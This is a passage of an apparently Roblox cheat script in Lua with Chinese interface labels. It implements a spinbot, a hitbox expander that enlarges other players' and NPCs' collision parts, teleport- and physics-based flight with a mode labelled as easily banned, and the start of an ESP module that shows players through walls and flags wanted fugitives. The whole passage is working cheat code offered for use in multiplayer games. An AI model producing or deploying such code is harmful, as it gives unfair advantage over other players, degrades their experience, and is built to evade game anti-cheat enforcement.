    local function stopVisual()
        if bin.renderConn then
            bin.renderConn:Disconnect()
            bin.renderConn = nil
        end
        bin.visualAngle = 0
    end

    local function stopAll()
        stopTeleport()
        stopVisual()
        bin.visualAngle = 0
        local _, hum = getHRP()
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
                hum.AutoRotate = true
            end)
        end
    end

    local function startTeleport()
        stopTeleport()
        local hrp, hum = getHRP()
        if not hrp or not hum then return end
        bin.lastTime = tick()
        bin.visualAngle = 0
        hum.AutoRotate = false

        bin.teleportConn = RunService.Heartbeat:Connect(function()
            if not bin.spinbotActive or bin.mode ~= "传送旋转" then return end
            local hrp = getHRP()
            if not hrp then
                stopTeleport()
                return
            end
            local now = tick()
            local dt  = math.min(now - bin.lastTime, 0.1)
            bin.lastTime = now
            bin.visualAngle = (bin.visualAngle + bin.currentSpeed * bin.direction * dt) % (math.pi * 2)
            hrp.CFrame = CFrame.new(hrp.Position) * makeRotationCF(bin.visualAngle)
        end)
    end

    local function startVisual(char)
        stopVisual()
        bin.visualAngle = 0
        bin.renderConn = RunService.RenderStepped:Connect(function(dt)
            if not bin.spinbotActive or bin.mode ~= "视觉旋转" then return end
            local c = char
            if not c or not c.Parent then return end
            local root = c:FindFirstChild("HumanoidRootPart")
            if not root then return end
            bin.visualAngle = (bin.visualAngle + bin.currentSpeed * bin.direction * dt) % (math.pi * 2)
            applyVisualRotation(root, bin.visualAngle)
        end)
    end

    local function engage()
        local char = plr.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local root = char:FindFirstChild("HumanoidRootPart")
        if not hum or not root then return end

        hum.AutoRotate = false
        if bin.mode == "传送旋转" then
            stopVisual()
            if not bin.teleportConn then
                startTeleport()
            end
        else
            stopTeleport()
            if not bin.renderConn then
                startVisual(char)
            end
        end
    end

    local function disengage()
        local char = plr.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        stopTeleport()
        stopVisual()
        if hum then hum.AutoRotate = true end
    end

    local function resetSpeedAndRebuild()
        if not bin.spinbotActive then return end
        bin.currentSpeed = 0
        bin.progress = 0
        local char = plr.Character
        local root = char and char:FindFirstChild("HumanoidRootPart")
        if not root then return end
        if bin.mode == "传送旋转" then
            stopVisual()
            stopTeleport()
            startTeleport()
        else
            stopTeleport()
            stopVisual()
            startVisual(char)
        end
    end

    RunService.Heartbeat:Connect(function(dt)
        if bin.rampEnabled then
            local goal = bin.spinbotActive and 1 or 0
            local step = dt / bin.rampTime
            if bin.progress < goal then
                bin.progress = math.min(bin.progress + step, goal)
            elseif bin.progress > goal then
                bin.progress = math.max(bin.progress - step, goal)
            end
            local eased = bin.progress * bin.progress
            bin.currentSpeed = bin.targetSpeed * eased
        else
            bin.currentSpeed = bin.spinbotActive and bin.targetSpeed or 0
            bin.progress = bin.spinbotActive and 1 or 0
        end

        if not bin.spinbotActive then
            if not bin.rampEnabled or bin.progress <= 0.01 then
                if bin.teleportConn or bin.renderConn then
                    disengage()
                end
            end
        end
    end)

    safe("w",function() return sec_T11:AddInput{"设置旋转速度","输入","10",function(Value)
            local n = tonumber(Value)
            if n and n == n and n ~= math.huge and n ~= -math.huge then
                bin.targetSpeed = n
            end
        end} end)

    safe("w",function() return sec_T11:AddDropdown{Name="旋转模式",Options={"传送旋转", "视觉旋转"},Default="传送旋转",Multi=false,Callback=function(selected)
            if selected == bin.mode then return end
            bin.mode = selected
            resetSpeedAndRebuild()
        end} end)

    safe("w",function() return sec_T11:AddDropdown{Name="旋转方向",Options={"顺时针", "逆时针"},Default="顺时针",Multi=false,Callback=function(selected)
            local newDir = (selected == "顺时针") and 1 or -1
            if newDir == bin.direction then return end
            bin.direction = newDir
            resetSpeedAndRebuild()
        end} end)

    safe("w",function() return sec_T11:AddDropdown{Name="旋转轴向",Options={"X 轴", "Y 轴", "Z 轴"},Default="Y 轴",Multi=false,Callback=function(selected)
            local newAxis = "Y"
            if selected == "X 轴" then newAxis = "X"
            elseif selected == "Y 轴" then newAxis = "Y"
            elseif selected == "Z 轴" then newAxis = "Z" end
            if newAxis == bin.axis then return end
            bin.axis = newAxis
            resetSpeedAndRebuild()
        end} end)

    safe("w",function() return sec_T11:AddToggle{"速度渐变",false,function(state)
            bin.rampEnabled = state
            if not state then
                bin.progress = bin.spinbotActive and 1 or 0
                bin.currentSpeed = bin.spinbotActive and bin.targetSpeed or 0
            else
                if bin.targetSpeed ~= 0 then
                    bin.progress = math.sqrt(math.clamp(bin.currentSpeed / bin.targetSpeed, 0, 1))
                end
            end
        end} end)

    safe("w",function() return sec_T11:AddToggle{"开启/关闭旋转",false,function(state)
            bin.spinbotActive = state

            if state then
                if not bin.rampEnabled then
                    bin.currentSpeed = bin.targetSpeed
                    bin.progress = 1
                else
                    bin.progress = 0
                    bin.currentSpeed = 0
                end

                if not plr.Character then
                    task.spawn(function()
                        plr.CharacterAdded:Wait()
                        engage()
                    end)
                else
                    engage()
                end
            end
            if not state and not bin.rampEnabled then
                disengage()
            end

            if bin.connection then
                bin.connection:Disconnect()
                bin.connection = nil
            end
            if state then
                bin.connection = plr.CharacterAdded:Connect(function()
                    task.wait(0.5)
                    if not bin.spinbotActive then return end
                    bin.progress = bin.rampEnabled and 0 or 1
                    bin.currentSpeed = bin.rampEnabled and 0 or bin.targetSpeed
                    engage()
                end)
            end
        end} end)
end)
end
do
local tab_T12 = safe("tab",function() return Window:AddTab{"范围","grid"} end)
local sec_T12 = tab_T12 and safe("sec",function() return tab_T12:AddSection("范围") end)
local about = sec_T12 or ({})
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")

    local HitboxConfig = {
        Size = 10,
        Transparency = 0.7,
        Active = false,
        TeamCheck = false,
        Color = "红色",
        Material = "霓虹",
        RainbowColor = false,
        CheckCorpses = false,
        ShowOutline = false,
        EnableCollision = false,
        GlowEffect = false,
        PulseEffect = false,
        AffectNPC = false,
        DefaultSize = Vector3.new(2, 2, 1),
        DefaultTransparency = 1,
        DefaultMaterial = "塑料",
        UpdateInterval = 0.1
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["蓝色"] = Color3.fromRGB(0, 0, 255),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["青色"] = Color3.fromRGB(0, 255, 255),
        ["橙色"] = Color3.fromRGB(255, 165, 0),
        ["紫色"] = Color3.fromRGB(128, 0, 128),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local MaterialMap = {
        ["霓虹"] = "Neon",
        ["塑料"] = "Plastic",
        ["木头"] = "Wood",
        ["石板"] = "Slate",
        ["混凝土"] = "Concrete",
        ["腐蚀金属"] = "CorrodedMetal",
        ["钻石板"] = "DiamondPlate",
        ["箔片"] = "Foil",
        ["草地"] = "Grass",
        ["冰"] = "Ice",
        ["大理石"] = "Marble",
        ["花岗岩"] = "Granite",
        ["砖块"] = "Brick",
        ["鹅卵石"] = "Pebble",
        ["沙子"] = "Sand",
        ["布料"] = "Fabric",
        ["光滑塑料"] = "SmoothPlastic",
        ["金属"] = "Metal",
        ["木板"] = "WoodPlanks",
        ["圆石"] = "Cobblestone"
    }

    local playerCharacters = {}
    local npcCharacters = {}
    local updateConnection = nil
    local updateTask = nil

    local function getRainbowColor()
        local hue = (tick() % 5) / 5
        return Color3.fromHSV(hue, 1, 1)
    end

    local function getPulseSize(baseSize)
        if not HitboxConfig.PulseEffect then
            return baseSize
        end
        local pulse = math.sin(tick() * 2) * 0.2 + 1
        return baseSize * pulse
    end

    local function isCorpse(character)
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        return humanoid and humanoid.Health <= 0
    end

    local function resetCharacterHitbox(character)
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        rootPart.Size = HitboxConfig.DefaultSize
        rootPart.Transparency = HitboxConfig.DefaultTransparency
        rootPart.Material = Enum.Material[MaterialMap[HitboxConfig.DefaultMaterial] or "Plastic"]
        rootPart.CanCollide = true
        local highlight = rootPart:FindFirstChildOfClass("Highlight")
        if highlight then highlight:Destroy() end
        local light = rootPart:FindFirstChildOfClass("PointLight")
        if light then light:Destroy() end
    end

    local function applyHitboxToCharacter(character)
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        if not HitboxConfig.Active then
            resetCharacterHitbox(character)
            return
        end
        if HitboxConfig.CheckCorpses and isCorpse(character) then
            resetCharacterHitbox(character)
            return
        end
        local currentSize = getPulseSize(HitboxConfig.Size)
        rootPart.Size = Vector3.new(currentSize, currentSize, currentSize)
        rootPart.Transparency = HitboxConfig.Transparency
        rootPart.Material = Enum.Material[MaterialMap[HitboxConfig.Material] or "Neon"]
        rootPart.CanCollide = HitboxConfig.EnableCollision
        if HitboxConfig.RainbowColor then
            rootPart.Color = getRainbowColor()
        else
            rootPart.Color = ColorMap[HitboxConfig.Color] or Color3.fromRGB(255, 0, 0)
        end

        if HitboxConfig.ShowOutline then
            local highlight = rootPart:FindFirstChildOfClass("Highlight") or Instance.new("Highlight")
            highlight.FillTransparency = 1
            highlight.OutlineColor = rootPart.Color
            highlight.OutlineTransparency = HitboxConfig.Transparency
            highlight.Parent = rootPart
        else
            local highlight = rootPart:FindFirstChildOfClass("Highlight")
            if highlight then highlight:Destroy() end
        end

        if HitboxConfig.GlowEffect then
            local pointLight = rootPart:FindFirstChildOfClass("PointLight") or Instance.new("PointLight")
            pointLight.Brightness = 5
            pointLight.Range = 15
            pointLight.Color = rootPart.Color
            pointLight.Parent = rootPart
        else
            local pointLight = rootPart:FindFirstChildOfClass("PointLight")
            if pointLight then pointLight:Destroy() end
        end
    end

    local function updateAllHitboxes()
        for player, character in pairs(playerCharacters) do
            if player == Players.LocalPlayer then continue end
            if HitboxConfig.TeamCheck and player.Team == Players.LocalPlayer.Team then
                resetCharacterHitbox(character)
                continue
            end
            applyHitboxToCharacter(character)
        end
        if HitboxConfig.AffectNPC then
            for character, _ in pairs(npcCharacters) do
                if character and character.Parent then
                    applyHitboxToCharacter(character)
                end
            end
        end
    end

    local function resetAllHitboxes()
        for _, character in pairs(playerCharacters) do
            resetCharacterHitbox(character)
        end
        for character, _ in pairs(npcCharacters) do
            resetCharacterHitbox(character)
        end
    end

    local function scanForNPCs()
        for _, obj in ipairs(Workspace:GetDescendants()) do
            if obj:IsA("Model") and obj:FindFirstChildOfClass("Humanoid") then
                if not Players:GetPlayerFromCharacter(obj) then
                    npcCharacters[obj] = true
                end
            end
        end
        for char, _ in pairs(npcCharacters) do
            if not char or not char.Parent then
                npcCharacters[char] = nil
            end
        end
    end

    local function onCharacterAdded(player, character)
        playerCharacters[player] = character
        task.wait(0.1)
        if HitboxConfig.Active then
            applyHitboxToCharacter(character)
        end
    end

    local function onPlayerAdded(player)
        player.CharacterAdded:Connect(function(character)
            onCharacterAdded(player, character)
        end)
        if player.Character then
            task.spawn(onCharacterAdded, player, player.Character)
        end
    end

    for _, player in ipairs(Players:GetPlayers()) do
        task.spawn(onPlayerAdded, player)
    end
    Players.PlayerAdded:Connect(onPlayerAdded)
    Players.PlayerRemoving:Connect(function(player)
        playerCharacters[player] = nil
    end)

    task.spawn(function()
        while true do
            if HitboxConfig.AffectNPC then
                scanForNPCs()
            end
            task.wait(2)
        end
    end)

    local function startUpdateLoop()
        if updateConnection then
            updateConnection:Disconnect()
            updateConnection = nil
        end
        if updateTask then
            task.cancel(updateTask)
            updateTask = nil
        end

        if HitboxConfig.Active then
            updateConnection = RunService.Heartbeat:Connect(function()
                updateAllHitboxes()
                task.wait(HitboxConfig.UpdateInterval)
            end)
            updateAllHitboxes()
        else
            resetAllHitboxes()
        end
    end

    safe("w",function() return sec_T12:AddToggle{"开启/关闭范围",false,function(state)
            HitboxConfig.Active = state
            startUpdateLoop()
        end} end)
    safe("w",function() return sec_T12:AddInput{"范围大小设置","输入","10",function(value)
            local num = tonumber(value)
            if num and num > 0 then
                HitboxConfig.Size = num
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end} end)
    safe("w",function() return sec_T12:AddInput{"范围透明度设置(0-1)","输入","0.7",function(value)
            local num = tonumber(value)
            if num and num >= 0 and num <= 1 then
                HitboxConfig.Transparency = num
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end} end)
    safe("w",function() return sec_T12:AddDropdown{Name="选择范围颜色",Options={"红色", "蓝色", "黄色", "绿色", "青色", "橙色", "紫色", "白色", "黑色", "彩虹色"},Default="红色",Multi=false,Callback=function(value)
            if ColorMap[value] then
                HitboxConfig.Color = value
                HitboxConfig.RainbowColor = (value == "彩虹色")
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end} end)
    safe("w",function() return sec_T12:AddDropdown{Name="选择范围材质",Options={
            "霓虹", "塑料", "木头", "石板", "混凝土", "腐蚀金属",
            "钻石板", "箔片", "草地", "冰", "大理石", "花岗岩",
            "砖块", "鹅卵石", "沙子", "布料", "光滑塑料", "金属",
            "木板", "圆石"
        },Default="霓虹",Multi=false,Callback=function(value)
            if MaterialMap[value] then
                HitboxConfig.Material = value
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"NPC范围",false,function(state)
            HitboxConfig.AffectNPC = state
            if state then
                scanForNPCs()
            end
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"队伍检测",false,function(state)
            HitboxConfig.TeamCheck = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"活体检测",false,function(state)
            HitboxConfig.CheckCorpses = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"显示轮廓",false,function(state)
            HitboxConfig.ShowOutline = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"启用/禁用碰撞",false,function(state)
            HitboxConfig.EnableCollision = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"发光效果",false,function(state)
            HitboxConfig.GlowEffect = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
    safe("w",function() return sec_T12:AddToggle{"脉动效果",false,function(state)
            HitboxConfig.PulseEffect = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end} end)
end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T13 = safe("tab",function() return Window:AddTab{"飞车","grid"} end)
    local sec_T13 = tab_T13 and safe("sec",function() return tab_T13:AddSection("飞车") end)
run = function(func) func() end

run(function()
    _G.FlightNoclipConfig = {
        Flight = {
            Speed = 30,
            Active = false,
            Mode = "传送",
            LockOrientation = false,

            MicroStepInterval = 0.001,
            MaxStepSize = 10,
            Connection = nil,

            BodyVelocity = nil,
            BodyGyro = nil,
            lastTime = 0
        }
    }
end)

run(function()
    _G.FlightNoclipServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local RunService = _G.FlightNoclipServices.RunService
    local LocalPlayer = _G.FlightNoclipServices.LocalPlayer
    local Workspace  = _G.FlightNoclipServices.Workspace
    local Flight     = _G.FlightNoclipConfig.Flight
    local flightConnection = nil

    local function getHRP()
        local character = LocalPlayer.Character
        return character and character:FindFirstChild("HumanoidRootPart"),
               character and character:FindFirstChild("Humanoid")
    end

    local function getTeleportRotation(hrp, camera)
        if Flight.LockOrientation then
            return camera.CFrame.Rotation
        end
        local look     = camera.CFrame.LookVector
        local flatLook = Vector3.new(look.X, 0, look.Z)
        if flatLook.Magnitude > 1e-3 then
            flatLook = flatLook.Unit
            return CFrame.lookAt(Vector3.zero, flatLook).Rotation
        end
        return hrp.CFrame.Rotation
    end

    local function updateFlightTeleport()
        if not Flight.Active then return end
        local hrp, hum = getHRP()
        local camera   = Workspace.CurrentCamera
        if not hrp or not camera then return end

        local now = tick()
        local dt  = math.min(now - Flight.lastTime, 0.1)
        Flight.lastTime = now

        local step      = camera.CFrame.LookVector * Flight.Speed * dt
        local targetPos = hrp.Position + step

        local currentPos = hrp.Position
        local remaining  = targetPos - currentPos
        local distance   = remaining.Magnitude

        if distance > 0 then
            local steps   = math.ceil(distance / Flight.MaxStepSize)
            local stepVec = remaining / steps
            for i = 1, steps do
                if not Flight.Active or Flight.Mode ~= "传送" then break end
                currentPos = currentPos + stepVec
                local rot = getTeleportRotation(hrp, camera)
                hrp.CFrame = CFrame.new(currentPos) * rot
                hrp.Velocity = Vector3.zero
            end
        else
            local rot = getTeleportRotation(hrp, camera)
            hrp.CFrame = CFrame.new(targetPos) * rot
            hrp.Velocity = Vector3.zero
        end

        if hum then
            hum:ChangeState(Enum.HumanoidStateType.Climbing)
        end
    end

    local function updateFlightPhysics()
        if not Flight.Active then return end
        local hrp = getHRP()
        local camera = Workspace.CurrentCamera
        if hrp and camera then
            if Flight.BodyGyro then
                Flight.BodyGyro.CFrame = camera.CFrame
            end
            if Flight.BodyVelocity then
                Flight.BodyVelocity.Velocity = camera.CFrame.LookVector * Flight.Speed
            end
        end
    end

    local function updateFlight()
        if not Flight.Active then return end
        if Flight.Mode == "传送" then
            updateFlightTeleport()
        else
            updateFlightPhysics()
        end
    end

    local function cleanupFlight()
        Flight.Active = false
        if Flight.BodyVelocity then
            Flight.BodyVelocity:Destroy()
            Flight.BodyVelocity = nil
        end
        if Flight.BodyGyro then
            Flight.BodyGyro:Destroy()
            Flight.BodyGyro = nil
        end
        if flightConnection then
            flightConnection:Disconnect()
            flightConnection = nil
        end
        local _, hum = getHRP()
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
            end)
        end
    end

    _G.FlightModule = {
        enable = function()
            local hrp = getHRP()
            if not hrp then return end

            cleanupFlight()
            Flight.Active = true
            Flight.lastTime = tick()

            if Flight.Mode == "物理" then
                Flight.BodyVelocity = Instance.new("BodyVelocity")
                Flight.BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
                Flight.BodyVelocity.Parent = hrp

                Flight.BodyGyro = Instance.new("BodyGyro")
                Flight.BodyGyro.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
                Flight.BodyGyro.Parent = hrp
            else
                local _, hum = getHRP()
                if hum then
                    hum:ChangeState(Enum.HumanoidStateType.Climbing)
                end
            end

            flightConnection = RunService.Heartbeat:Connect(updateFlight)
        end,

        disable = function()
            cleanupFlight()
        end,

        setSpeed = function(speed)
            Flight.Speed = math.clamp(speed or 30, 1, 1000)
        end,

        setMode = function(mode)

            if mode == "物理[易封禁]" then mode = "物理" end
            if mode ~= "传送" and mode ~= "物理" then return end
            local wasActive = Flight.Active
            if wasActive then
                cleanupFlight()
            end
            Flight.Mode = mode
            if wasActive then
                _G.FlightModule.enable()
            end
        end,

        setLockOrientation = function(lock)
            Flight.LockOrientation = lock and true or false
        end,

        getMode = function()
            return Flight.Mode
        end
    }
end)

run(function()
    local Services   = _G.FlightNoclipServices
    local RunService = Services.RunService
    local Flight     = _G.FlightNoclipConfig.Flight
    local flightToggle = nil
    local showQuickSwitch    = false
    local lockQuickSwitch    = false
    local savedQuickPosition = UDim2.new(0, 10, 0.5, -25)
    local quickGui           = nil
    local quickButton        = nil
    local rainbowConnection  = nil

    local function updateQuickButtonView()
        if not quickButton then return end
        if Flight.Active then
            quickButton.Text = "飞车: 开"
            quickButton.TextColor3 = Color3.fromRGB(0, 255, 0)
        else
            quickButton.Text = "飞车: 关"
            quickButton.TextColor3 = Color3.fromRGB(255, 0, 0)
        end
    end

    local function startRainbowAnimation()
        if rainbowConnection then
            rainbowConnection:Disconnect()
            rainbowConnection = nil
        end
        if not quickButton then return end
        local stroke = quickButton:FindFirstChild("RainbowStroke")
        if not stroke then return end
        rainbowConnection = RunService.RenderStepped:Connect(function()
            if not stroke or not stroke.Parent then
                if rainbowConnection then
                    rainbowConnection:Disconnect()
                    rainbowConnection = nil
                end
                return
            end
            local hue = tick() % 5 / 5
            stroke.Color = Color3.fromHSV(hue, 1, 1)
        end)
    end

    local function destroyQuickSwitch()
        if rainbowConnection then
            rainbowConnection:Disconnect()
            rainbowConnection = nil
        end
        if quickGui then
            quickGui:Destroy()
            quickGui = nil
            quickButton = nil
        end
    end

    local function createQuickSwitch()
        destroyQuickSwitch()
        if not showQuickSwitch then return end
        quickGui = Instance.new("ScreenGui")
        quickGui.Name = "FlightQuickSwitch"
        quickGui.ResetOnSpawn = false
        quickGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        quickGui.Parent = game:GetService("CoreGui")
        quickButton = Instance.new("TextButton")
        quickButton.Name = "FlightButton"
        quickButton.Size = UDim2.new(0, 80, 0, 35)
        quickButton.Position = savedQuickPosition
        quickButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        quickButton.BackgroundTransparency = 0.4
        quickButton.BorderSizePixel = 0
        quickButton.Font = Enum.Font.GothamSemibold
        quickButton.TextSize = 12
        quickButton.TextWrapped = true
        quickButton.Parent = quickGui

        if lockQuickSwitch then
            quickButton.Active = false
            quickButton.Draggable = false
            quickButton.Selectable = false
        else
            quickButton.Active = true
            quickButton.Draggable = true
            quickButton.Selectable = true
        end

        local buttonCorner = Instance.new("UICorner")
        buttonCorner.CornerRadius = UDim.new(0, 8)
        buttonCorner.Parent = quickButton
        local buttonStroke = Instance.new("UIStroke")
        buttonStroke.Name = "RainbowStroke"
        buttonStroke.Thickness = 1.5
        buttonStroke.Color = Color3.fromRGB(255, 0, 0)
        buttonStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        buttonStroke.LineJoinMode = Enum.LineJoinMode.Round
        buttonStroke.Parent = quickButton
        updateQuickButtonView()
        startRainbowAnimation()

        quickButton.MouseButton1Click:Connect(function()
            local newState = not Flight.Active
            Flight.Active = newState
            if newState then
                _G.FlightModule.enable()
            else
                _G.FlightModule.disable()
            end
            updateQuickButtonView()
            if flightToggle and type(flightToggle.SetState) == "function" then
                flightToggle:SetState(newState)
            end
        end)

        quickButton:GetPropertyChangedSignal("Position"):Connect(function()
            if not lockQuickSwitch then
                savedQuickPosition = quickButton.Position
            end
        end)
    end

    local function updateQuickSwitchLock()
        if not quickButton then return end
        if lockQuickSwitch then
            quickButton.Active = false
            quickButton.Draggable = false
            quickButton.Selectable = false
            quickButton.Position = savedQuickPosition
        else
            quickButton.Active = true
            quickButton.Draggable = true
            quickButton.Selectable = true
        end
    end

    safe("w",function() return sec_T13:AddToggle{"开始飞行",false,function(state)
            Flight.Active = state
            if state then
                _G.FlightModule.enable()
            else
                _G.FlightModule.disable()
            end
            updateQuickButtonView()
        end} end)

    safe("w",function() return sec_T13:AddDropdown{Name="飞行模式",Options={"传送", "物理[易封禁]"},Default="传送",Multi=false,Callback=function(v)
            _G.FlightModule.setMode(v)
        end} end)

    safe("w",function() return sec_T13:AddToggle{"锁定飞行朝向",false,function(state)
            _G.FlightModule.setLockOrientation(state)
        end} end)

    safe("w",function() return sec_T13:AddInput{"飞行速度","输入","50",function(input)
            local speed = tonumber(input)
            if speed then
                _G.FlightModule.setSpeed(speed)
            end
        end} end)
    safe("w",function() return sec_T13:AddToggle{"显示飞行快捷键悬浮窗",false,function(state)
            showQuickSwitch = state
            if state then
                createQuickSwitch()
            else
                destroyQuickSwitch()
            end
        end} end)
    safe("w",function() return sec_T13:AddToggle{"固定悬浮窗位置",false,function(state)
            lockQuickSwitch = state
            updateQuickSwitchLock()
        end} end)
end)

run(function()
    local LocalPlayer = _G.FlightNoclipServices.LocalPlayer
    local Flight      = _G.FlightNoclipConfig.Flight
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if Flight.Active then
            _G.FlightModule.disable()
            Flight.Active = false
        end
    end)
end)

end
do
    local tab_T14 = safe("tab",function() return Window:AddTab{"ESP","grid"} end)
    local sec_T14 = tab_T14 and safe("sec",function() return tab_T14:AddSection("ESP") end)
    local ET = sec_T14 or ({})
local run = function(func) func() end

run(function()
    local playerESPEnabled = false
    local espData          = { trackers = {}, connections = {} }
    local selectedTeams    = {}
    local allTeamNames     = {"Chef", "Civilian", "Delivery", "Farmer", "Fire", "Police", "Medical", "Prisoner", "Road Service", "Transit"}
    local teamChineseNames = {
        Chef = "厨师", Civilian = "平民", Delivery = "配送员", Farmer = "农民", Fire = "消防员",
        Police = "警察", Medical = "医护人员", Prisoner = "囚犯", ["Road Service"] = "道路服务", Transit = "交通"
    }
    for _, teamName in ipairs(allTeamNames) do selectedTeams[teamName] = true end
    local teamColors = {
        Chef = Color3.fromRGB(255, 200, 0), Civilian = Color3.fromRGB(100, 200, 255), Delivery = Color3.fromRGB(255, 150, 50),
        Farmer = Color3.fromRGB(50, 200, 50), Fire = Color3.fromRGB(255, 50, 50), Police = Color3.fromRGB(50, 100, 255),
        Medical = Color3.fromRGB(255, 50, 255), Prisoner = Color3.fromRGB(255, 150, 150),
        ["Road Service"] = Color3.fromRGB(255, 255, 100), Transit = Color3.fromRGB(100, 255, 255)
    }
    local FUGITIVE_COLOR = Color3.fromRGB(255, 90, 60)

    local espElements = {
        name = false,
        distance = false,
        health = false,
        highlight = false,
        tracer = false,
        box = false,
        headDot = false,
        skeleton = false,
        hpBar = false,
        aliveCheck = false,
        wallCheck = false,
        friendCheck = false,
    }

    local tracerOrigin = "屏幕底部"
    local textPosition = "上方"
    local showFugitive = true

    local SKELETON_R15 = {
        {"Head", "UpperTorso"}, {"UpperTorso", "LowerTorso"}, {"UpperTorso", "LeftUpperArm"},
        {"LeftUpperArm", "LeftLowerArm"}, {"LeftLowerArm", "LeftHand"}, {"UpperTorso", "RightUpperArm"},
        {"RightUpperArm", "RightLowerArm"}, {"RightLowerArm", "RightHand"}, {"LowerTorso", "LeftUpperLeg"},
        {"LeftUpperLeg", "LeftLowerLeg"}, {"LeftLowerLeg", "LeftFoot"}, {"LowerTorso", "RightUpperLeg"},
        {"RightUpperLeg", "RightLowerLeg"}, {"RightLowerLeg", "RightFoot"}
    }
    local SKELETON_R6 = {
        {"Head", "Torso"}, {"Torso", "Left Arm"}, {"Torso", "Right Arm"}, {"Torso", "Left Leg"}, {"Torso", "Right Leg"}
    }
    local MAX_BONES = #SKELETON_R15

    local function getSkeletonBones(model)
        if model:FindFirstChild("UpperTorso") and model:FindFirstChild("LowerTorso") then return SKELETON_R15 end
        return SKELETON_R6
    end

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart") or ch:FindFirstChild("UpperTorso") or ch:FindFirstChild("Torso") or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then return part.Position end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then return ap end
        return nil
    end

    local function isFugitive(player)
        if not player then return false end
        local wantedLevel = player:GetAttribute("WantedLevel")
        if wantedLevel and wantedLevel > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function isFriend(player)
        if not espElements.friendCheck then return false end
        if player == game.Players.LocalPlayer then return false end
        local localPlayer = game.Players.LocalPlayer
        if player.IsFriendsWith then
            return player:IsFriendsWith(localPlayer.UserId)
        end
        return false
    end

    local function isVisibleThroughWall(targetPart)
        if not espElements.wallCheck then return true end
        local localPlayer = game.Players.LocalPlayer
        local myChar = localPlayer.Character
        if not myChar then return true end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart") or myChar:FindFirstChild("Head")
        if not myRoot then return true end
        if not targetPart then return false end
        local origin = myRoot.Position
        local dir = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {myChar, localPlayer}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            if hit.Instance:IsDescendantOf(targetPart.Parent) then return true end
            return false
        end
        return true
    end

    local ESP_VISIBILITY_PARTS = {
        "Head", "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm", "LeftUpperLeg", "RightUpperLeg"
    }

    local function hasAnyVisiblePart(character)
        if not espElements.wallCheck then return true end
        if not character then return false end
        for _, name in ipairs(ESP_VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and isVisibleThroughWall(part) then return true end
        end
        return false
    end

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.hpBarScreen then tracker.hpBarScreen:Destroy() end
            if tracker.box then tracker.box:Remove() end
            if tracker.headDot then tracker.headDot:Remove() end
            if tracker.skeletonLines then
                for _, line in ipairs(tracker.skeletonLines) do line:Remove() end
            end
            if tracker.characterConnection then tracker.characterConnection:Disconnect() end
            if tracker.update then tracker.update:Disconnect() end
            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
            if tracker.teamConnection then tracker.teamConnection:Disconnect() end
            if tracker.combatConn1 then tracker.combatConn1:Disconnect() end
            if tracker.combatConn2 then tracker.combatConn2:Disconnect() end
